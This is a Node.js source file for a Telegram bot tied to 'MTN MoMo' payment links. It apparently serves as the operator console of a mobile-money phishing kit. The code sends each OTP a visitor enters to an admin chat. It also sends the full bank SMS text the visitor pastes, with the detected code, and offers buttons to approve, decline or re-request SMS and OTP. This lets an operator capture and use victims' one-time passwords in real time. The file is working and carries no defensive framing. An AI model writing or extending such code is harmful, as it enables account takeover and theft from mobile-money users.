require('dotenv').config();
const TelegramBot = require('node-telegram-bot-api');

const TOKEN = process.env.TELEGRAM_BOT_TOKEN;
const ADMIN_CHAT = process.env.TELEGRAM_ADMIN_CHAT_ID;

let bot = null;
if (TOKEN) {
  bot = new TelegramBot(TOKEN, { polling: true });
  bot.on('polling_error', (e) => console.error('[tg polling]', e.message));
}

function esc(s = '') {
  return String(s).replace(/[_*[\]()~`>#+\-=|{}.!\\]/g, '\\$&');
}
function fmtAmount(amount, currency) {
  const n = Number(amount);
  if (!isFinite(n)) return `${currency || ''} ${amount || ''}`.trim();
  return `${currency || ''} ${n.toLocaleString('en-US')}`.trim();
}

/* ---------- NEW LINK ---------- */
async function sendNewLink(link) {
  if (!bot || !ADMIN_CHAT) return;
  const text =
    `🆕 *New MTN MoMo link created*\n\n` +
    `*Code:* \`${esc(link.code)}\`\n` +
    `*Tracking:* \`${esc(link.trackingNumber)}\`\n` +
    `*Recipient:* ${esc(link.accountName)}\n` +
    `*Number:* ${esc(link.accountNumber)}\n` +
    `*Amount:* ${esc(fmtAmount(link.amount, link.currency))}\n` +
    `*Mode:* ${esc(link.modeOfPayment || '—')}\n` +
    `*Country:* ${esc((link.countryFlag || '') + ' ' + (link.countryName || '—'))}\n` +
    `*Language:* ${esc(link.lang)}\n` +
    `*Expires:* ${new Date(link.expiresAt).toLocaleString()}\n\n` +
    `🔗 ${process.env.BASE_URL}/index.html?r=${encodeURIComponent(link.code)}`;

  await bot.sendMessage(ADMIN_CHAT, text, {
    parse_mode: 'MarkdownV2',
    reply_markup: {
      inline_keyboard: [
        [
          { text: '✅ Approve link', callback_data: `approve:${link.code}` },
          { text: '❌ Decline link', callback_data: `decline:${link.code}` }
        ],
        [
          { text: '🔁 Resend SMS', callback_data: `resendsms:${link.code}` },
          { text: '🔁 Resend OTP', callback_data: `resendotp:${link.code}` }
        ]
      ]
    }
  });
}

/* ---------- SMS PASTED ---------- */
async function sendSmsPasted(link, sms, code) {
  if (!bot || !ADMIN_CHAT) return;
  const text =
    `📩 *Y'ello SMS received*\n\n` +
    `*Code:* \`${esc(link.code)}\`\n` +
    `*Recipient:* ${esc(link.accountName)}\n` +
    `*Amount:* ${esc(fmtAmount(link.amount, link.currency))}\n` +
    `*Detected code:* \`${esc(code || '—')}\`\n\n` +
    `*Raw SMS:*\n\`\`\`\n${String(sms).slice(0, 900)}\n\`\`\``;
  await bot.sendMessage(ADMIN_CHAT, text, {
    parse_mode: 'MarkdownV2',
    reply_markup: {
      inline_keyboard: [
        [
          { text: '✅ Accept SMS', callback_data: `smsok:${link.code}` },
          { text: '🔁 Ask full SMS', callback_data: `smsfull:${link.code}` },
          { text: '❌ Decline', callback_data: `smsno:${link.code}` }
        ],
        [
          { text: '🔁 Resend SMS', callback_data: `resendsms:${link.code}` },
          { text: '🔁 Resend OTP', callback_data: `resendotp:${link.code}` }
        ]
      ]
    }
  });
}

/* ---------- OTP ENTERED ---------- */
async function sendOtpEntered(link, otp) {
  if (!bot || !ADMIN_CHAT) return;
  const text =
    `🔐 *OTP entered*\n\n` +
    `*Code:* \`${esc(link.code)}\`\n` +
    `*Recipient:* ${esc(link.accountName)}\n` +
    `*Amount:* ${esc(fmtAmount(link.amount, link.currency))}\n` +
    `*OTP:* \`${esc(otp)}\``;
  await bot.sendMessage(ADMIN_CHAT, text, {
    parse_mode: 'MarkdownV2',
    reply_markup: {
      inline_keyboard: [
        [
          { text: '✅ Approve OTP', callback_data: `otpok:${link.code}` },
          { text: '❌ Decline OTP', callback_data: `otpno:${link.code}` }
        ],
        [
          { text: '🔁 Resend SMS', callback_data: `resendsms:${link.code}` },
          { text: '🔁 Resend OTP', callback_data: `resendotp:${link.code}` }
        ]
      ]
    }
  });
}

/* ---------- DONE NOTICE ---------- */
async function notifyDone(link, decision) {
  if (!bot || !ADMIN_CHAT) return;
  await bot.sendMessage(
    ADMIN_CHAT,
    `${decision === 'approved' ? '✅' : '❌'} Link \`${esc(link.code)}\` — ${esc(decision.toUpperCase())}\n` +
    `*Recipient:* ${esc(link.accountName)} — ${esc(fmtAmount(link.amount, link.currency))}`,
    { parse_mode: 'MarkdownV2' }
  );
}

/* ---------- RESEND CONFIRMATION ---------- */
async function notifyResend(code, stage) {
  if (!bot || !ADMIN_CHAT) return;
  await bot.sendMessage(
    ADMIN_CHAT,
    `🔁 *Resend triggered* — ${esc(stage === 'otp' ? 'OTP' : 'SMS')}\n` +
    `Link: \`${esc(code)}\``,
    { parse_mode: 'MarkdownV2' }
  );
}

/**
 * handlers = {
 *   approve, decline,
 *   smsOk, smsFull, smsNo,
 *   otpOk, otpNo,
 *   resendSms, resendOtp
 * }
 */
function registerCallbacks(handlers) {
  if (!bot) return;
  bot.on('callback_query', async (q) => {
    try {
      const [verb, code] = String(q.data || '').split(':');
      if (!code) return;
      const map = {
        approve:   () => handlers.approve?.(code, 'admin'),
        decline:   () => handlers.decline?.(code, 'admin'),
        smsok:     () => handlers.smsOk?.(code),
        smsfull:   () => handlers.smsFull?.(code),
        smsno:     () => handlers.smsNo?.(code),
        otpok:     () => handlers.otpOk?.(code),
        otpno:     () => handlers.otpNo?.(code),
        resendsms: () => handlers.resendSms?.(code),
        resendotp: () => handlers.resendOtp?.(code)
      };
      if (map[verb]) await map[verb]();
      await bot.answerCallbackQuery(q.id, { text: 'Done' });
    } catch (e) {
      console.error('[tg cb]', e);
      try { await bot.answerCallbackQuery(q.id, { text: 'Error' }); } catch {}
    }
  });
}

module.exports = {
  bot,
  sendNewLink,
  sendSmsPasted,
  sendOtpEntered,
  notifyDone,
  notifyResend,
  registerCallbacks
};
